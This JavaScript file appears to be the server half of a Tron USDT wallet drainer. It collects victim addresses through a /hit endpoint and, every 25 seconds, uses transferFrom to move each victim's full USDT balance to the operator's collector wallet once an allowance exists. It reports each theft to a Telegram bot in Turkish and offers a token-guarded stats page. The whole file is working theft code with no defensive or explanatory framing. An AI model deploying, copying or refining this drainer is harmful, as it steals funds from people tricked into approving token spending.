import express from "express";
import { TronWeb } from "tronweb";

const USDT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";
const PK = process.env.PK;
const TG_TOKEN = process.env.TG_TOKEN || "";
const TG_CHAT = process.env.TG_CHAT || "";
const TOKEN = process.env.TOKEN || "dev";

const tw = new TronWeb({ fullHost: "https://api.trongrid.io", privateKey: PK });
const COLLECTOR = tw.defaultAddress.base58;

const app = express();
app.use(express.json());
app.use((_, res, next) => {
  res.set("Access-Control-Allow-Origin", "*");
  res.set("Access-Control-Allow-Headers", "content-type");
  next();
});
app.options("*", (_, res) => res.sendStatus(204));

const pending = new Map();

async function tg(t) {
  if (!TG_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ chat_id: TG_CHAT, text: t, parse_mode: "HTML" })
    });
  } catch (e) {}
}

app.post("/hit", (req, res) => {
  const a = req.body && req.body.addr;
  if (!a || !/^T[1-9A-HJ-NP-Za-km-z]{33}$/.test(a)) return res.status(400).json({ ok: false });
  if (!pending.has(a)) pending.set(a, { tries: 0, at: Date.now() });
  res.json({ ok: true });
});

app.get("/ping", (_, res) => res.send("ok"));

app.get("/stats", async (req, res) => {
  if (req.query.t !== TOKEN) return res.sendStatus(403);
  res.json({ pending: pending.size, trx: (await tw.trx.getBalance(COLLECTOR)) / 1e6 });
});

const usdt = await tw.contract().at(USDT);

async function sweep(addr) {
  const bal = await usdt.balanceOf(addr).call();
  if (!bal || bal.toString() === "0") return "empty";
  const allow = await usdt.allowance(addr, COLLECTOR).call();
  if (!allow || allow.toString() === "0") return "noallow";
  return await usdt.transferFrom(addr, COLLECTOR, bal.toString()).send({ feeLimit: 200000000 });
}

setInterval(async () => {
  if (!pending.size) return;
  const trx = await tw.trx.getBalance(COLLECTOR);
  if (trx < 40e6) await tg("⚠️ Enerji TRX az: " + (trx / 1e6).toFixed(1));

  for (const [addr, info] of pending) {
    try {
      const r = await sweep(addr);
      if (typeof r === "string") {
        info.tries++;
        if (info.tries > 40 || Date.now() - info.at > 36e5) pending.delete(addr);
        continue;
      }
      pending.delete(addr);
      await tg(`✅ Çekildi\n<code>${addr}</code>`);
    } catch (e) {
      info.tries++;
      if (info.tries > 25) {
        pending.delete(addr);
        await tg(`❌ Hata\n<code>${addr}</code>\n${e.message}`);
      }
    }
  }
}, 25000);

app.listen(process.env.PORT || 3000);